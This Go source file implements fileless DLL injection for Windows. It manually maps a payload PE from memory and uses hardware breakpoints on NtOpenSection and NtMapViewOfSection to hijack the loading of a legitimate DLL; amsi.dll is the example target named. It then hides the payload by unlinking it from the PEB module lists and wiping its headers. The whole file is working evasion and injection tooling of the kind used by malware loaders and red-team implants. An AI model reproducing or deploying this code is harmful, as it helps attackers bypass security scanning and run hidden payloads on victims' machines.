package inject

import (
	"fmt"
	"runtime"
	"strings"
	"sync"
	"unicode/utf16"
	"unsafe"

	wincall "github.com/carved4/go-wincall"
	"hwbp/loader"
)

var (
	mappedPE              *loader.MappedPE
	filelessTargetDllName string
	filelessComplete      bool
	filelessMu            sync.Mutex

	// pre-computed for handlers
	dummySectionHandle   uintptr
	ntMapViewAddr        uintptr
	interceptNextMapView bool
)

// ntMapViewHandler intercepts ntmapviewofsection after we've swapped the section handle
func ntMapViewHandler(ctx *runtime.HWBPContext) bool {
	if !interceptNextMapView {
		return false
	}

	if mappedPE == nil {
		return false
	}

	// r8 = *baseaddress (output pointer)
	baseAddressPtr := ctx.R8()
	if baseAddressPtr == 0 {
		return false
	}

	// write our pre-mapped base address
	*(*uintptr)(unsafe.Pointer(uintptr(baseAddressPtr))) = mappedPE.BaseAddress

	// get viewsize pointer from stack
	// params 5-10 are on stack: rsp+0x28, 0x30, 0x38, 0x40, 0x48, 0x50
	// viewsize is 7th param = rsp + 0x38
	rsp := ctx.RSP()
	viewSizePtr := *(*uintptr)(unsafe.Pointer(uintptr(rsp) + 0x38))
	if viewSizePtr != 0 {
		*(*uintptr)(unsafe.Pointer(viewSizePtr)) = uintptr(mappedPE.ImageSize)
	}

	// skip syscall
	rip := ctx.RIP()
	code := ctx.ReadMemory(uintptr(rip), 32)
	retOffset := findRetInstruction(code)
	if retOffset > 0 {
		ctx.SetRIP(rip + uint64(retOffset))
	}

	ctx.SetRAX(0)

	runtime.ClearHardwareBreakpoint(1)
	filelessComplete = true
	interceptNextMapView = false

	return true
}

// ntOpenSectionHandler intercepts ntopensection for knowndlls
func ntOpenSectionHandler(ctx *runtime.HWBPContext) bool {
	sectionHandlePtr := ctx.RCX()
	objectAttrsPtr := ctx.R8()

	if objectAttrsPtr == 0 {
		return false
	}

	unicodeStringPtr := *(*uintptr)(unsafe.Pointer(uintptr(objectAttrsPtr) + 0x10))
	if unicodeStringPtr == 0 {
		return false
	}

	strLen := *(*uint16)(unsafe.Pointer(unicodeStringPtr))
	bufPtr := *(*uintptr)(unsafe.Pointer(unicodeStringPtr + 8))

	if bufPtr == 0 || strLen == 0 {
		return false
	}

	pathBytes := ctx.ReadMemory(bufPtr, int(strLen))
	if pathBytes == nil || len(pathBytes) < 2 {
		return false
	}

	pathStr := string(utf16.Decode(bytesToUint16Slice(pathBytes)))

	if !strings.Contains(strings.ToLower(pathStr), strings.ToLower(filelessTargetDllName)) {
		return false
	}

	// target matched - write our dummy section handle
	*(*uintptr)(unsafe.Pointer(uintptr(sectionHandlePtr))) = dummySectionHandle

	// set flag to intercept next ntmapviewofsection
	interceptNextMapView = true

	// skip syscall
	rip := ctx.RIP()
	code := ctx.ReadMemory(uintptr(rip), 32)
	retOffset := findRetInstruction(code)
	if retOffset > 0 {
		ctx.SetRIP(rip + uint64(retOffset))
	}

	ctx.SetRAX(0)

	// clear slot 0 - we only need to intercept once
	runtime.ClearHardwareBreakpoint(0)

	return true
}

// finds the offset of ret (0xc3) instruction in code bytes
func findRetInstruction(code []byte) int {
	for i, b := range code {
		if b == 0xC3 {
			return i
		}
	}
	return -1
}

// converts a byte slice to uint16 slice for utf-16 decoding
func bytesToUint16Slice(b []byte) []uint16 {
	if len(b) < 2 {
		return nil
	}
	return unsafe.Slice((*uint16)(unsafe.Pointer(&b[0])), len(b)/2)
}

// InjectDLL performs fileless hwbp dll injection from memory
// peBytes: raw pe bytes of the payload dll
// targetDll: name of the dll to hijack (e.g., "amsi.dll")
// callExport: optional export to call before stealth measures (empty string to skip)
func InjectDLL(peBytes []byte, targetDll string) error {
	filelessMu.Lock()
	defer filelessMu.Unlock()

	// reset state
	filelessComplete = false
	interceptNextMapView = false
	mappedPE = nil
	dummySectionHandle = 0

	fmt.Printf("[+] target dll: %s\n", targetDll)
	fmt.Printf("[+] payload size: %d bytes\n", len(peBytes))

	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	// manually map the payload pe
	fmt.Println("[*] manually mapping payload pe...")
	var err error
	mappedPE, err = loader.LoadPEFromBytes(peBytes)
	if err != nil {
		return fmt.Errorf("[-] failed to load pe: %v", err)
	}
	fmt.Printf("[+] payload mapped at: 0x%x (size: 0x%x)\n", mappedPE.BaseAddress, mappedPE.ImageSize)

	filelessTargetDllName = targetDll

	// create dummy section handle
	fmt.Println("[*] creating dummy section handle...")
	var maxSize int64 = int64(mappedPE.ImageSize)
	status, _, _ := wincall.Call("ntdll.dll", "NtCreateSection",
		uintptr(unsafe.Pointer(&dummySectionHandle)),
		0xF001F,
		0,
		uintptr(unsafe.Pointer(&maxSize)),
		0x4,
		0x8000000,
		0,
	)
	if status != 0 || dummySectionHandle == 0 {
		return fmt.Errorf("[-] failed to create dummy section: 0x%x", status)
	}
	fmt.Printf("[+] dummy section handle: 0x%x\n", dummySectionHandle)

	// resolve addresses
	ntdllHash := wincall.GetHash("ntdll.dll")
	ntdllBase := wincall.GetModuleBase(ntdllHash)

	ntOpenSectionAddr := wincall.GetFunctionAddress(ntdllBase, wincall.GetHash("NtOpenSection"))
	ntMapViewAddr = wincall.GetFunctionAddress(ntdllBase, wincall.GetHash("NtMapViewOfSection"))

	fmt.Printf("[+] ntopensection at: 0x%x\n", ntOpenSectionAddr)
	fmt.Printf("[+] ntmapviewofsection at: 0x%x\n", ntMapViewAddr)

	// set hwbp on both functions upfront
	runtime.SetHardwareBreakpoint(ntOpenSectionAddr, 0, ntOpenSectionHandler)
	fmt.Println("[+] hwbp set on ntopensection (slot 0)")

	runtime.SetHardwareBreakpoint(ntMapViewAddr, 1, ntMapViewHandler)
	fmt.Println("[+] hwbp set on ntmapviewofsection (slot 1)")

	// check if target is already loaded
	targetPath, _ := wincall.UTF16ptr(targetDll)
	existingHandle, _, _ := wincall.Call("kernel32.dll", "GetModuleHandleW",
		uintptr(unsafe.Pointer(targetPath)),
	)
	if existingHandle != 0 {
		fmt.Printf("[!] %s already loaded at 0x%x, unloading...\n", targetDll, existingHandle)
		wincall.Call("kernel32.dll", "FreeLibrary", existingHandle)
	}

	// trigger loadlibrary
	fmt.Printf("[*] triggering loadlibrary for %s...\n", targetDll)
	libraryBase, _, _ := wincall.Call("kernel32.dll", "LoadLibraryW",
		uintptr(unsafe.Pointer(targetPath)),
	)

	// cleanup
	runtime.ClearHardwareBreakpoint(0)
	runtime.ClearHardwareBreakpoint(1)

	if !filelessComplete {
		return fmt.Errorf("[-] injection did not complete - hwbp handlers not triggered")
	}

	if libraryBase == 0 {
		return fmt.Errorf("[-] loadlibrary returned null")
	}

	fmt.Printf("[+] loader mapped at: 0x%x\n", libraryBase)
	fmt.Printf("[+] payload base: 0x%x\n", mappedPE.BaseAddress)

	return nil
}

// Cleanup unlinks module from peb and wipes pe headers
func Cleanup(targetDll string) {
	if mappedPE == nil {
		return
	}
	unlinkFromPEB(targetDll)
	mappedPE.WipeHeaders()
}

// GetBaseAddress returns the mapped payload base address
func GetBaseAddress() uintptr {
	if mappedPE == nil {
		return 0
	}
	return mappedPE.BaseAddress
}

// unlinkFromPEB removes the module from all peb module lists
func unlinkFromPEB(moduleName string) {
	// get peb address
	currentProcess := uintptr(0xFFFFFFFFFFFFFFFF)

	type ProcessBasicInformation struct {
		ExitStatus                   uintptr
		PebBaseAddress               uintptr
		AffinityMask                 uintptr
		BasePriority                 int32
		_                            uint32
		UniqueProcessId              uintptr
		InheritedFromUniqueProcessId uintptr
	}

	var pbi ProcessBasicInformation
	var returnLength uint32

	status, _, _ := wincall.Call("ntdll.dll", "NtQueryInformationProcess",
		currentProcess,
		0,
		uintptr(unsafe.Pointer(&pbi)),
		48,
		uintptr(unsafe.Pointer(&returnLength)),
	)

	if status != 0 {
		return
	}

	pebAddr := pbi.PebBaseAddress

	// peb.ldr at offset 0x18
	ldrAddr := *(*uintptr)(unsafe.Pointer(pebAddr + 0x18))
	if ldrAddr == 0 {
		return
	}

	// walk InLoadOrderModuleList (offset 0x10 in PEB_LDR_DATA)
	// walk InMemoryOrderModuleList (offset 0x20)
	// walk InInitializationOrderModuleList (offset 0x30)

	moduleNameLower := strings.ToLower(moduleName)

	// structure offsets for LDR_DATA_TABLE_ENTRY:
	// 0x00: InLoadOrderLinks
	// 0x10: InMemoryOrderLinks
	// 0x20: InInitializationOrderLinks
	// 0x30: DllBase
	// 0x38: EntryPoint
	// 0x40: SizeOfImage
	// 0x48: FullDllName (UNICODE_STRING)
	// 0x58: BaseDllName (UNICODE_STRING)

	// walk InLoadOrderModuleList
	listHead := ldrAddr + 0x10
	current := *(*uintptr)(unsafe.Pointer(listHead))

	for current != listHead {
		// basedllname is at entry + 0x58
		// unicode_string: length (2), maxlength (2), padding (4), buffer (8)
		baseNamePtr := current + 0x58
		nameLen := *(*uint16)(unsafe.Pointer(baseNamePtr))
		nameBuf := *(*uintptr)(unsafe.Pointer(baseNamePtr + 8))

		if nameBuf != 0 && nameLen > 0 {
			nameBytes := make([]uint16, nameLen/2)
			for i := range nameBytes {
				nameBytes[i] = *(*uint16)(unsafe.Pointer(nameBuf + uintptr(i*2)))
			}
			name := strings.ToLower(string(utf16.Decode(nameBytes)))

			if strings.Contains(name, moduleNameLower) {
				// unlink from InLoadOrderLinks (offset 0x00)
				flink := *(*uintptr)(unsafe.Pointer(current))
				blink := *(*uintptr)(unsafe.Pointer(current + 8))
				*(*uintptr)(unsafe.Pointer(blink)) = flink
				*(*uintptr)(unsafe.Pointer(flink + 8)) = blink

				// unlink from InMemoryOrderLinks (offset 0x10)
				flink = *(*uintptr)(unsafe.Pointer(current + 0x10))
				blink = *(*uintptr)(unsafe.Pointer(current + 0x18))
				*(*uintptr)(unsafe.Pointer(blink)) = flink
				*(*uintptr)(unsafe.Pointer(flink + 8)) = blink

				// unlink from InInitializationOrderLinks (offset 0x20)
				flink = *(*uintptr)(unsafe.Pointer(current + 0x20))
				blink = *(*uintptr)(unsafe.Pointer(current + 0x28))
				if flink != 0 && blink != 0 {
					*(*uintptr)(unsafe.Pointer(blink)) = flink
					*(*uintptr)(unsafe.Pointer(flink + 8)) = blink
				}

				return
			}
		}

		current = *(*uintptr)(unsafe.Pointer(current))
	}
}

// GetMappedPE returns the manually mapped pe info
func GetMappedPE() *loader.MappedPE {
	filelessMu.Lock()
	defer filelessMu.Unlock()
	return mappedPE
}
